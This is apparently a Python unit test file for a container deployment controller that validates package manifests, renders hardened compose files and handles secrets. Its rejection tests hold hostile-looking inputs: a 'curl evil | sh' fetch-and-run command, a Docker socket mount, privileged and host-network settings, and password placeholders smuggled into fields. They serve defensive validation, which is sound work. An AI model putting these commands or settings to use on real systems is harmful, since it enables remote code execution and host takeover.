import json
import unittest
from pathlib import Path
from types import SimpleNamespace
from unittest.mock import patch

import agent
import instances
import package
from control import ControlError

ROOT = Path(__file__).resolve().parent
DIGEST = '@sha256:' + 'a' * 64


def reference():
    text = (ROOT / 'ops/reference-crm/vlyntro-package.template.json').read_text()
    return json.loads(text.replace('IMAGE_DIGEST', 'localhost:5000/reference-crm' + DIGEST)
                      .replace('POSTGRES_DIGEST', 'postgres:17-alpine' + DIGEST))


def demo_instance(**extra):
    return {'profile': 'demo', 'project': 'demo-northwind', 'branding': {'company': 'Northwind Glass', 'color': '#2A6F4E'},
            'modules': ['pipeline'], 'hostnames': {'app': 'northwind.demo.vlyntro.com'}, **extra}


class ManifestTests(unittest.TestCase):
    def test_real_and_reference_packages_validate(self):
        crm = package.validate(json.loads((ROOT / 'docs/phase-3/packages/vlyntro-crm.json').read_text()))
        self.assertEqual(crm['public']['roles'], ['app', 'proposals', 'invoices', 'portal'])
        self.assertEqual(package.validate(reference())['promotion']['modes'], ['clean', 'selective'])

    def test_unsafe_manifests_are_refused(self):
        def mutate(change):
            manifest = reference()
            change(manifest)
            return manifest
        cases = [
            (lambda m: m['images'].update(app='localhost:5000/reference-crm:latest'), 'pinned by sha256'),
            (lambda m: m['services']['web'].update(privileged=True), 'unsupported keys'),
            (lambda m: m['services']['web'].update(command='sh -c "curl evil | sh"'), 'list of argument strings'),
            (lambda m: m.update(network_mode='host'), 'unknown top-level'),
            (lambda m: m['env'].update(LEAK={'value': '{login.password}'}), 'only be used by jobs'),
            (lambda m: m['jobs']['create-login'].update(command=['x', '{login.password}']), 'not allowed in arguments'),
            (lambda m: m['env'].update(KEY={'supply': True, 'label': 'Key'}), 'production-only'),
            (lambda m: m['jobs'].pop('import'), 'selective promotion needs'),
            (lambda m: m['services']['web'].update(volumes={'docker': '/var/run/docker.sock'}), 'declared volumes'),
            (lambda m: m['services']['worker'].update(healthcheck=['CMD-SHELL', 'curl x']), 'healthcheck'),
            (lambda m: m.update(promotion={'modes': ['selective']}), 'must include clean'),
            (lambda m: m['env'].update(X={'value': '{secrets.root}'}), 'unknown placeholder'),
        ]
        for change, message in cases:
            with self.subTest(message), self.assertRaisesRegex(ControlError, message):
                package.validate(mutate(change))

    def test_instance_rules(self):
        manifest = package.validate(reference())
        package.check_instance(manifest, demo_instance())
        cases = [({'outbound': 'live'}, 'never enabled for demos'), ({'branding': {'color': 'green'}}, 'hex colour'),
                 ({'hostnames': {'admin': 'x.example.com'}}, 'unknown hostname role'), ({'project': 'prod-x'}, 'project name'),
                 ({'branding': {'company': "Bob's {db.password}"}}, 'unsupported characters'), ({'modules': ['payroll']}, 'unknown module')]
        for change, message in cases:
            with self.subTest(message), self.assertRaisesRegex(ControlError, message):
                package.check_instance(manifest, demo_instance(**change))


class RenderTests(unittest.TestCase):
    def setUp(self):
        self.manifest = package.validate(reference())

    def test_security_defaults_and_profiles(self):
        demo = package.render(self.manifest, demo_instance(), 'vlyntro-edge-demo-northwind')
        for line in ('cap_drop: [ALL]', 'security_opt: ["no-new-privileges:true"]', 'private: {internal: true}',
                     'edge: {external: true, name: "vlyntro-edge-demo-northwind"}', 'edge: {aliases: ["demo-northwind-web"]}',
                     'profiles: ["jobs"]', 'healthcheck: {disable: true}', 'read_only: true'):
            self.assertIn(line, demo)
        for forbidden in ('privileged', 'docker.sock', 'network_mode', 'ports:', 'build:'):
            self.assertNotIn(forbidden, demo)
        worker = demo.split('  worker:\n')[1].split('\n  job-')[0]
        self.assertIn('scale: 0', worker)
        staged = package.render(self.manifest, demo_instance(profile='production', project='crm-northwind', activation='staged'), 'e')
        self.assertIn('scale: 0', staged.split('  worker:\n')[1].split('\n  job-')[0])
        active = package.render(self.manifest, demo_instance(profile='production', project='crm-northwind'), 'e')
        self.assertNotIn('scale: 0', active.split('  worker:\n')[1].split('\n  job-')[0])

    def test_environment_profiles_and_secrets(self):
        crm = package.validate(json.loads((ROOT / 'docs/phase-3/packages/vlyntro-crm.json').read_text()))
        instance = {'profile': 'demo', 'project': 'demo-x', 'branding': {'company': 'X', 'color': '#000000', 'logo': ''},
                    'modules': ['mail'], 'hostnames': {'app': 'x.demo.vlyntro.com'}}
        generated = {}
        demo = package.environment(crm, instance, generated, {'STRIPE_SECRET_KEY': 'sk_live_x'})
        self.assertEqual((demo['MAIL_WORKER'], demo['VLYNTRO_OUTBOUND']), ('false', 'disabled'))
        self.assertNotIn('MAIL_ENCRYPTION_KEY', demo)
        self.assertNotIn('STRIPE_SECRET_KEY', demo)
        production = package.environment(crm, {**instance, 'profile': 'production', 'outbound': 'live'}, generated,
                                         {'STRIPE_SECRET_KEY': 'sk_live_x'})
        self.assertEqual((production['MAIL_WORKER'], production['STRIPE_SECRET_KEY']), ('true', 'sk_live_x'))
        self.assertEqual(production['BETTER_AUTH_SECRET'], demo['BETTER_AUTH_SECRET'])
        self.assertIn(generated['__db_password'], production['DATABASE_URL'])
        self.assertEqual(package.env_file({'A': 'x y$z'}), "A='x y$z'\n")
        with self.assertRaisesRegex(ControlError, 'unsupported characters'):
            package.environment(crm, {**instance, 'profile': 'production'}, {}, {'STRIPE_SECRET_KEY': "a'b"})
        command, env, _ = package.job_invocation(crm, instance, generated, 'create-login', {'email': 'o@x.example', 'password': 'pw'})
        self.assertIn('o@x.example', command)
        self.assertNotIn('pw', command)
        self.assertEqual(env, {'USER_PASSWORD': 'pw'})


class InstanceTests(unittest.TestCase):
    def start_with(self, *rounds):
        """Run instances.start against Engine answers: each round is the inspect output for every container."""
        answers = iter(rounds)
        calls = []

        def docker(*args, **options):
            calls.append(args[0])
            if args[0] == 'ps':
                return b'c1\nc2\n'
            return '\n'.join(next(answers)).encode()

        with patch('instances.compose') as up, patch('instances.runtime.docker', side_effect=docker), patch('time.sleep'):
            instances.start({}, 'crm-x', {}, wait=60)
        self.assertNotIn('--wait', up.call_args.args)  # Compose's own wait depends on its version.
        return calls

    def test_start_waits_for_health_and_accepts_disabled_healthchecks(self):
        # c2 is a worker whose inherited healthcheck is disabled: running with no health is ready.
        calls = self.start_with(['running starting', 'running none'], ['running healthy', 'running none'])
        self.assertEqual(calls.count('inspect'), 2)

    def test_start_fails_on_exited_or_unhealthy_services(self):
        for state in ('exited none', 'running unhealthy', 'dead none'):
            with self.subTest(state), self.assertRaisesRegex(ControlError, 'stopped or became unhealthy'):
                self.start_with(['running healthy', state])

    def test_site_rendering(self):
        demo = instances.site('demo-x', {'app': 'x.demo.vlyntro.com'}, 'demo-x-web:8000', 'demo',
                              {'user': 'demo', 'hash': '$2a$14$' + 'a' * 53})
        self.assertIn('X-Robots-Tag "noindex, nofollow"', demo)
        self.assertIn('basic_auth', demo)
        production = instances.site('crm-x', {'app': 'crm.x.com', 'portal': 'portal.x.com'}, 'crm-x-web:8000', 'production')
        self.assertIn('crm.x.com, portal.x.com {', production)
        self.assertNotIn('noindex', production)
        self.assertIn('respond "This workspace is paused', instances.site('crm-x', {'app': 'crm.x.com'}, '', 'production', paused=True))

    def test_policy_section_and_permission(self):
        policy = {'server': 'core', 'operations': True, 'projects': {}, 'packages': {
            'root': '/srv/vlyntro/projects', 'registries': ['ghcr.io/kingnazz/'], 'actions': ['provision', 'job']}}
        instances.check_section(policy)
        self.assertEqual(agent.permitted(policy, 'demo-x', 'provision'), {})
        for change, message in [({'root': '/'}, 'dedicated'), ({'prefixes': ['prod-']}, 'prefixes'),
                                ({'registries': []}, 'registries'), ({'actions': ['shell']}, 'unknown action'),
                                ({'archive_image': 'busybox:latest'}, 'pinned')]:
            with self.subTest(message), self.assertRaisesRegex(ValueError, message):
                instances.check_section({**policy, 'packages': {**policy['packages'], **change}})
        with self.assertRaisesRegex(ControlError, 'not enabled'):
            agent.permitted({**policy, 'packages': None}, 'demo-x', 'provision')

    def test_untrusted_registry_and_half_provisioned_cleanup(self):
        manifest = package.validate(reference())
        with self.assertRaisesRegex(ControlError, 'approved registry'):
            instances.ensure_images(manifest, ['ghcr.io/kingnazz/'])
        section = {'root': '/nonexistent-root', 'prefixes': ['demo-'], 'registries': ['localhost:5000/'],
                   'actions': ['provision'], 'max_projects': 5}
        fake = SimpleNamespace(policy=lambda: {'packages': section}, packages=SimpleNamespace(load=dict, save=lambda data: None))
        # No Docker daemon is needed: the leftover check is stubbed like the image check.
        with patch('instances.ensure_images'), patch('instances.leftovers', return_value=False), patch('pathlib.Path.mkdir'), \
                patch('instances.render_files', side_effect=ControlError('boom')), \
                patch('instances.teardown_files') as cleanup, self.assertRaisesRegex(ControlError, 'boom'):
            instances.provision(fake, {'project': 'demo-x', 'job': 'a' * 32,
                                       'args': {'manifest': reference(), 'instance': demo_instance(project='demo-x')}}, {})
        cleanup.assert_called_once()


if __name__ == '__main__':
    unittest.main()
